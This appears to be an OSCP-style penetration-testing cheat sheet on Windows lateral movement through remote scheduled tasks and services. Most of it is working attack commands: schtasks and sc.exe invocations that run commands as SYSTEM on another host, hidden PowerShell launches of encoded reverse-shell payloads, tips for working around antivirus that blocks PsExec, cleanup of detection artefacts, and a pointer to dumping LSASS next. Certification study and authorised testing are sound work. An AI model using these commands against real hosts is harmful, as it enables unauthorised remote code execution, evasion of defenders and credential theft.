# Scheduled Tasks & Services

## When

You have **local admin** credentials on a Windows host and PsExec is blocked by AV, or WMI and WinRM are filtered. Both techniques use built-in binaries, so nothing has to be uploaded.

## Goal

Run a command or a payload on the remote host through the Task Scheduler or the Service Control Manager.

## How it works

```text
schtasks  → creates a task that runs as SYSTEM or as a chosen user
sc.exe    → creates a service whose binary is your command
```

> Both need SMB (445) or RPC (135) reachable and local admin on the target. Neither leaves a permanent service if you delete it afterwards.

## Scheduled task

### Create and run

```cmd
schtasks /s <host> /u <domain>\<user> /p <pass> /create /tn "updater" /tr "cmd.exe /c whoami > C:\Windows\Temp\out.txt" /sc once /st 00:00 /ru SYSTEM
```

```cmd
schtasks /s <host> /u <domain>\<user> /p <pass> /run /tn "updater"
```

> `/ru SYSTEM` runs the task as SYSTEM. `/sc once /st 00:00` is a dummy schedule: you trigger it manually with `/run`.

```cmd
schtasks /s <host> /u <domain>\<user> /p <pass> /query /tn "updater" /fo LIST /v
```

> Confirms the task exists and shows the last result code.

### Delete it afterwards

```cmd
schtasks /s <host> /u <domain>\<user> /p <pass> /delete /tn "updater" /f
```

> Always clean up: a leftover task is a change to the target and a detection artefact.

### Reverse shell

```cmd
schtasks /s <host> /u <domain>\<user> /p <pass> /create /tn "updater" /tr "powershell -nop -w hidden -e <base64>" /sc once /st 00:00 /ru SYSTEM
schtasks /s <host> /u <domain>\<user> /p <pass> /run /tn "updater"
```

> Start the listener before `/run`. The base64 must be UTF-16LE: see [[OSCP/TTP/🧩 Pre-exploitation/Shells/Windows/Windows Shells|Windows Shells]].

### From PowerShell

```powershell
$cred = New-Object System.Management.Automation.PSCredential('<domain>\<user>', (ConvertTo-SecureString '<pass>' -AsPlainText -Force))
Invoke-Command -ComputerName <host> -Credential $cred -ScriptBlock {
    $a = New-ScheduledTaskAction -Execute 'cmd.exe' -Argument '/c whoami > C:\Windows\Temp\out.txt'
    $p = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount
    Register-ScheduledTask -TaskName 'updater' -Action $a -Principal $p
    Start-ScheduledTask -TaskName 'updater'
}
```

> `Invoke-Command` needs WinRM. Use it only when WinRM is open; otherwise stay with `schtasks /s`.

## Service

### Create and start

```cmd
sc.exe \\<host> create updater binPath= "cmd.exe /c whoami > C:\Windows\Temp\out.txt" start= demand
sc.exe \\<host> start updater
```

> The space after `binPath=` and `start=` is required: `sc.exe` parses `key= value` with a space. Without it the command fails with a parameter error.

```cmd
sc.exe \\<host> qc updater
sc.exe \\<host> query updater
```

> `qc` shows the configuration, `query` the state. A service that starts and stops immediately usually means the binary path is wrong.

### Delete it afterwards

```cmd
sc.exe \\<host> delete updater
```

> A service that stays behind is a persistence artefact and a detection signal.

### Reverse shell

```cmd
sc.exe \\<host> create updater binPath= "powershell -nop -w hidden -e <base64>" start= demand
sc.exe \\<host> start updater
```

> The service runs as `LocalSystem` by default. Start the listener first.

## Which one to use

| Situation | Use |
| --- | --- |
| Need SYSTEM, no upload | `schtasks /ru SYSTEM` |
| Need a specific user context | `schtasks /ru <user>` |
| Task Scheduler disabled by policy | `sc.exe create` |
| AV blocks `PSEXESVC` | either of the two |
| Need output back | redirect to a file, then read it over SMB |

> Both are noisier than `wmiexec`: they create an object on the target. Use them when the quieter options are blocked.

## Common mistakes

```text
schtasks: "Access is denied"     → not local admin, or /u format wrong
Task runs but nothing happens    → /tr path wrong, or the command needs a full path
sc.exe: "The specified service does not exist"  → created on the wrong host, or deleted
sc.exe parameter error           → missing space after binPath= or start=
Service starts and stops at once → binary path invalid; check with qc
Payload never connects           → listener not running, or base64 not UTF-16LE
```

## Next

| Finding | Go to |
| --- | --- |
| SYSTEM shell | dump LSASS, then move again |
| Need a quieter method | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WMI\|WMI]] |
| WinRM open | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WinRM\|WinRM]] |
| Need the hash | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Tools/PsExec|PsExec]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WMI|WMI]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WinRM|WinRM]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Remote Execution|SMB Remote Execution]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
